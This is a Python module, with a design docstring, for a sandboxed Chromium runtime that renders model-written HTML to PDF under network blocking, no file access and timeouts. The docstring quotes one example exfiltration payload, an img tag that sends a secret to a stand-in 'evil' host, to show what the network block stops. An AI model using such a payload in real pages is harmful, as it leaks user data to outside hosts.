"""THE BROWSER RUNTIME — one Chromium, reached one way from both planes.

`render_pdf(html)` is its only method today, and PDF is deliberately not the point: the
maintainer asked for "generate pdf" and, unprompted, for a future tool that RUNS the app,
finds bugs and reproduces them. Those are the same runtime, so what is designed here is
the seam and not the renderer (GENERAL_CHAT_SPLIT_PLAN §2, "PDF = first method of a
browser runtime").

WHERE THE NEXT METHODS GO. `call(method, *args, check=...)` is method-AGNOSTIC: it picks a
backend and calls that name on it. So `navigate(url)`, `click(selector)`, `screenshot()`
and `console()` are each ONE line here —

    def screenshot(url) -> Result:
        return call('screenshot', url, check=_is_png)

— plus that method on each backend. A backend that has not grown the method yet is skipped
BY NAME rather than crashing (`test_a_backend_that_cannot_do_the_method_is_skipped_by_name`),
which is what lets a method land on one plane first without faking parity on the other.
Nothing about dispatch, ordering, availability or the honest miss changes when one does.

THREE BACKENDS, AND THE STRONGEST CONTAINMENT WINS. The two isolated ones are registered
by the cloud plane (`devtools.apps.DevtoolsConfig.ready`), never by this module, because
nothing here may import Django. The API image must never grow a Chromium, so on that plane
there is no in-process browser to fall back to.

  • `cage` (isolated) — Playwright's Chromium inside the untrusted-execution cage the repo
    already has: rootless Podman, `cap-drop=ALL`, read-only rootfs, an internal network
    with no route and no DNS, per-render wall clock. Chromium is baked into
    `Dockerfile.cage`. Available only where there is a rootless podman, which the API
    container (root, no podman) is not.

  • `renderer` (isolated) — the render sidecar (`services/renderer`, the `renderer` service
    in both compose files): its own image and container, `network_mode: none`, read-only
    rootfs, no capabilities, non-root, no environment, a fresh process and Chromium per
    page. The API reaches it over a unix socket on a shared tmpfs volume
    (`devtools.browser_renderer`). This is the one that answers a cloud chat turn, which
    renders inside the web worker's streaming response.

  • `playwright` (in-process) — the desktop plane's own Chromium. Not a new dependency:
    `services/backend/requirements-desktop.txt` already pins playwright, the desktop bundles
    `chromium-headless-shell` under `resources/pw-browsers`, and `spawnargs.js` already
    hands the orchestrator `PLAYWRIGHT_BROWSERS_PATH`. There is no channel from the
    orchestrator process into Electron's main process (every `ipcMain.handle` is
    renderer→main), so a hidden `BrowserWindow` would have meant inventing one; this
    Chromium is already shipped, already pointed at, and already the one `preview` drove.

WHAT THIS BROWSER CAN AND CANNOT REACH. The HTML is written by a MODEL, so it is untrusted
input reaching a browser, and every backend is narrowed to the same guarantees:

  • NO NETWORK. In-process: `context.route('**/*', abort)` — every request the page makes
    (image, stylesheet, script, font, fetch, XHR) is aborted by Playwright before it leaves
    the process, so `<img src="http://evil/?secret">` exfiltrates nothing. In the cage:
    the netns has no default route and no DNS, which is topological rather than a promise.
    In the sidecar: both — the same route-abort, inside a container with no network at all.

  • NO LOCAL FILES. The document is `set_content` on `about:blank`; it is NEVER a `file://`
    navigation. Chromium refuses file subresources to a non-file document, so the page has
    no path to the user's disk. In the cage there is additionally nothing on the filesystem
    to read: no checkout is mounted, the rootfs is read-only, and `/tmp` is a sized tmpfs.
    The sidecar is the same, and holds no secret in its environment either.

  • BOUNDED. `RENDER_TIMEOUT_MS` in-process; the same number plus the podman `--timeout`
    backstop in the cage, or plus the sidecar's own wall, after which it kills the render's
    whole process tree. A page that spins is a sentence, not a hung turn.

JavaScript stays ON: a report or a chart written as HTML is a normal thing to ask for, and
with no network and no disk the script has nothing to reach. That trade is stated here
rather than left implicit.

NOTHING RAISES PAST THE SEAM. `Result.error` is a sentence for the person and the model —
the same rule `outputs.py` and `integrations.database.chat_tool` follow — because a turn
that cannot render a PDF should hand back the HTML and say so, not die.

Tests: `llm_core/tests/test_browser_seam.py` (hermetic; one real-Chromium case, skipped
when Playwright is absent).
Run from services/:
    PYTHONPATH=. python3 -m unittest llm_core.tests.test_browser_seam -v
"""

from dataclasses import dataclass

#: How long ONE page gets, in-process and in the cage alike. A render is a static document
#: with no network, so seconds is generous; the ceiling exists because the model wrote the
#: page and `while(true)` is a thing a model writes.
RENDER_TIMEOUT_MS = 20_000

#: Paper the PDF is laid out on. A4 rather than Letter because the answer is read on a
#: screen far more often than it is printed, and A4 is the wider audience's default.
PAGE_FORMAT = 'A4'
PAGE_MARGIN = {'top': '12mm', 'bottom': '12mm', 'left': '12mm', 'right': '12mm'}


@dataclass
class Result:
    """What one browser call produced, or why nothing did.

    `data` is the method's own payload (PDF bytes today; a PNG, a console log, a DOM
    snapshot later), so it is deliberately untyped here — the CHECK a caller passes to
    `call` is what pins the shape, next to the method that knows it.
    """

    ok: bool = False
    data: object = None
    backend: str = ''  # which browser produced it; named in the turn's account
    error: str = ''  # the sentence when nothing did


#: Registered backends. A plane registers its own (the cloud plane's cage from Django's
#: app-ready, the in-process one at the bottom of this module); ORDER OF REGISTRATION IS
#: NOT PRIORITY — `backends()` puts isolated backends first, so the cage cannot lose a
#: race to an import.
_BACKENDS: list = []


def register(backend) -> None:
    """Offer a browser to the seam. Re-registering a name REPLACES it, so a second
    app-ready (Django loads this twice under some runners) cannot queue two cages."""
    _BACKENDS[:] = [b for b in _BACKENDS if b.name != backend.name] + [backend]


def backends() -> list:
    """Every backend, ISOLATED ONES FIRST — the strongest containment available runs the
    untrusted HTML. `sorted` is stable, so registration order still breaks a tie."""
    return sorted(_BACKENDS, key=lambda b: 0 if getattr(b, 'isolated', False) else 1)


def call(method: str, *args, check=None, **kwargs) -> Result:
    """Run `method` on the first backend that can, and say what happened.

    Every reason a backend did not answer is COLLECTED, not swallowed: the sentence a
    person finally reads names each browser and what was wrong with it, because "the PDF
    could not be rendered" without a why is the one answer nobody can act on.
    """
    tried = []
    for backend in backends():
        fn = getattr(backend, method, None)
        if fn is None:
            tried.append(f'{backend.name} cannot {method} yet')
            continue
        if not backend.available():
            tried.append(f'{backend.name} is not available here')
            continue
        try:
            data = fn(*args, **kwargs)
        except Exception as exc:  # noqa: BLE001 — a missing browser is an answer, not a crash
            tried.append(f'{backend.name} failed: {_why(exc)}')
            continue
        bad = check(data) if check else ''
        if bad:
            tried.append(f'{backend.name} {bad}')
            continue
        return Result(ok=True, data=data, backend=backend.name)
    return Result(error=_no_browser(method, tried))


def render_pdf(html: str) -> Result:
    """The one method today: an HTML string in, PDF bytes out."""
    return call('render_pdf', html, check=_is_pdf)


def _is_pdf(data) -> str:
    """Refuse anything that is not a PDF, however plausible it looked.

    THE FAILURE THIS EXISTS FOR: a backend that hands back the HTML it was given, or an
    error page, or nothing. Storing that under a `.pdf` name is the one outcome worse than
    no PDF at all — the person downloads a file that will not open and nothing said why.
    """
    if not isinstance(data, bytes) or not data:
        return 'produced no bytes'
    if data[:4] != b'%PDF':
        return 'produced something that is not a PDF'
    return ''


def _no_browser(method: str, tried: list) -> str:
    if not tried:
        return f'no browser runtime is registered here, so nothing can {method}'
    return f'no browser here could {method} — ' + '; '.join(tried)


def _why(exc) -> str:
    """The failure, short, with no absolute path in it — the same discipline
    `outputs.store_failure` keeps, and for the same reader."""
    text = (str(exc) or type(exc).__name__).strip().splitlines()[0]
    return text[:200]


# ── the in-process backend ───────────────────────────────────────────────────


def render_with_playwright(html: str) -> bytes:
    """Render one page with a local Chromium, and let it reach NOTHING.

    Called in-process (the desktop plane), inside the cage container (`cage_entrypoint
    --phase render`) and inside the render sidecar (`renderer.worker`), which is why it is a
    plain function: both images carry `llm_core`, so the renderer is one implementation
    running in three postures rather than three implementations that can drift.

    Those entrypoints call THIS, never `render_pdf` — a dispatcher inside a container could
    pick an isolated backend again and call back out of the place it is already running in.
    """
    from playwright.sync_api import sync_playwright

    with sync_playwright() as pw:
        browser = pw.chromium.launch(headless=True)
        try:
            context = browser.new_context()
            # NO NETWORK: aborted inside Playwright, before the request leaves this process.
            context.route('**/*', lambda route: route.abort())
            page = context.new_page()
            page.set_default_timeout(RENDER_TIMEOUT_MS)
            # NO LOCAL FILES: an about:blank document, never a file:// navigation.
            page.set_content(html, wait_until='load')
            return page.pdf(
                format=PAGE_FORMAT,
                margin=PAGE_MARGIN,
                print_background=True,
                prefer_css_page_size=True,
            )
        finally:
            browser.close()  # a failed render must not leave a Chromium behind


class PlaywrightBrowser:
    name = 'playwright'
    #: NOT isolated: this Chromium runs as the person, under their own user account. It is
    #: narrowed by route-abort and about:blank (see the module docstring), which is a real
    #: boundary for a static document and is NOT the cage's boundary. On the cloud plane it
    #: is structurally absent — the API image carries no playwright; only the cage's and the
    #: render sidecar's images do.
    isolated = False

    def available(self) -> bool:
        try:
            import playwright.sync_api  # noqa: F401
        except Exception:  # noqa: BLE001 — not installed, half-installed, no binary
            return False
        return True

    def render_pdf(self, html: str) -> bytes:
        return render_with_playwright(html)


register(PlaywrightBrowser())
